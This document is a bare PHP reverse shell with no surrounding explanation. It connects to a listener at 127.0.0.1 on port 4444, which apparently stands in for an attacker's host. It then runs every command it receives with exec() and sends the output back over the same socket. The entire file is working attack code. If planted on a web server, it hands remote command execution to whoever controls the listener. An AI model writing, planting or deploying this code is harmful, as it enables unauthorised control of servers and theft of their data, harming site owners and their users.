<?php
$sock = @fsockopen('127.0.0.1', 4444);
if ($sock === false) { exit(1); }
while (!feof($sock)) {
  $cmd = fgets($sock);
  if ($cmd === false) { break; }
  $lines = array();
  exec($cmd . ' 2>&1', $lines);
  fwrite($sock, implode("\n", $lines) . "\n");
}
fclose($sock);
